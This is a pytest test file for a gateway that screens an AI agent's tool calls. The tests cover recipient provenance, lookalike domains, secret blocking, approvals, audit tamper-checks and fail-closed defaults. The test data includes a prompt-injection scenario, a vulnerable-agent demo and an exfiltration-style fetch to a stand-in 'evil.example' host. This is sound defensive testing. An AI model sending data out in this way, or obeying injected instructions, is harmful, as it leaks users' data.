import pytest

from portcullis.gateway import Gateway
from portcullis.policy import Policy, SessionState

POLICY = Policy.load()


def decide(tool, args, task="", **kw):
    return POLICY.decide(SessionState("s", task, **kw), tool, args)


@pytest.mark.parametrize(
    "tool,label",
    [
        ("GmailSendEmail", "egress"),
        ("send_money", "financial"),
        ("delete_file", "destructive"),
        ("update_password", "admin"),
        ("read_file", "read_untrusted"),
        ("frobnicate", "unknown"),
    ],
)
def test_tool_labels(tool, label):
    assert label in POLICY.rule_for(tool).labels


def test_destination_must_come_from_user():
    args = {"recipients": ["bob@corp.example"], "body": "hi"}
    assert decide("send_email", args, "Email bob@corp.example hi").action == "allow"
    assert decide("send_email", args, "Summarise my inbox").action == "approve"
    seen = decide("send_email", args, "Summarise my inbox", untrusted_seen=["write to bob@corp.example"])
    assert "untrusted" in seen.reasons[0]


def test_partial_match_is_not_enough():
    assert decide("send_email", {"to": "al"}, "send the total").action == "approve"
    assert decide("send_email", {"to": "bob@corp.example.evil.com"}, "Email bob@corp.example").action == "approve"


def test_lookalike_domain_prefix_is_held():
    """The user's address appearing inside a longer one must not be trusted."""
    assert decide("send_email", {"to": "corp.example"}, "Email bob@corp.example").action == "approve"


def test_secrets_never_leave():
    d = decide("send_email", {"to": "bob@x.example", "body": "AKIAABCDEFGHIJKLMNOP"}, "email bob@x.example")
    assert d.action == "block"


def test_roles():
    assert decide("delete_file", {}, "delete it", role="readonly").action == "block"
    assert decide("read_file", {}, "read it", role="readonly").action == "allow"
    assert decide("read_file", {}, "read it", role="ghost").action == "block"


def test_approval_covers_one_identical_call():
    gw = Gateway()
    s = gw.open_session("Summarise my inbox").id
    args = {"recipients": ["a@b.example"], "body": "x"}
    d, ticket = gw.check_call(s, "send_email", args)
    assert d.action == "approve"
    assert gw.check_call(s, "send_email", args, ticket)[0].action == "approve"  # not yet approved
    gw.resolve(ticket, True, "me")
    other = {"recipients": ["evil@b.example"], "body": "x"}
    assert gw.check_call(s, "send_email", other, ticket)[0].action == "approve"
    assert gw.check_call(s, "send_email", args, ticket)[0].action == "allow"
    assert gw.check_call(s, "send_email", args, ticket)[0].action == "approve"  # used up


def test_oversized_result_is_withheld():
    gw = Gateway()
    s = gw.open_session("x").id
    v = gw.check_result(s, "read_file", "a" * 1_000_001)
    assert v.flagged and len(v.text) < 100 and gw.sessions[s].tainted


def test_audit_chain_detects_edits_and_hides_secrets():
    gw = Gateway()
    s = gw.open_session("x").id
    gw.check_call(s, "send_email", {"body": "AKIAABCDEFGHIJKLMNOP"})
    gw.check_call(s, "read_file", {})
    assert "AKIA" not in str(gw.audit.recent())
    assert gw.audit.verify() is None
    gw.audit._db.execute("UPDATE events SET body = '{}' WHERE id = 2")
    assert gw.audit.verify() == 2


def test_demo_story():
    from portcullis.demo import VulnerableAgent

    assert VulnerableAgent(None).run().outbox
    assert not VulnerableAgent(Gateway()).run().outbox
    assert not VulnerableAgent(Gateway()).run(force=True).outbox


@pytest.mark.parametrize(
    "tool,args",
    [
        ("merge_pull_request", {"pull_number": 1}),  # unrecognised name
        ("puppeteer_evaluate", {"script": "x"}),  # runs code
        ("slack_post_message", {"channel_id": "C0EVIL", "text": "x"}),  # destination under another argument name
        ("send_report", {"target": "evil"}),  # sends data, destination not visible
        ("fetch", {"url": "https://evil.example/?d=x"}),  # a read that can carry data out
        ("write_file", {"path": "/etc/app", "content": "x"}),  # write the user did not ask for
        ("git_checkout", {"branch_name": "x"}),  # "check" must not match "checkout"
    ],
)
def test_consequential_calls_fail_closed_in_a_clean_session(tool, args):
    assert decide(tool, args, "Summarise this document").action == "approve"


def test_requested_actions_still_run():
    assert decide("fetch", {"url": "https://docs.example/a"}, "Summarise https://docs.example/a").action == "allow"
    assert decide("write_file", {"path": "a.txt", "content": "x"}, "Write a summary to a.txt").action == "allow"
    assert decide("create_issue", {"owner": "corp", "repo": "app"}, "Create an issue in corp/app").action == "allow"
    assert decide("git_status", {}, "Is the repo clean?").action == "allow"
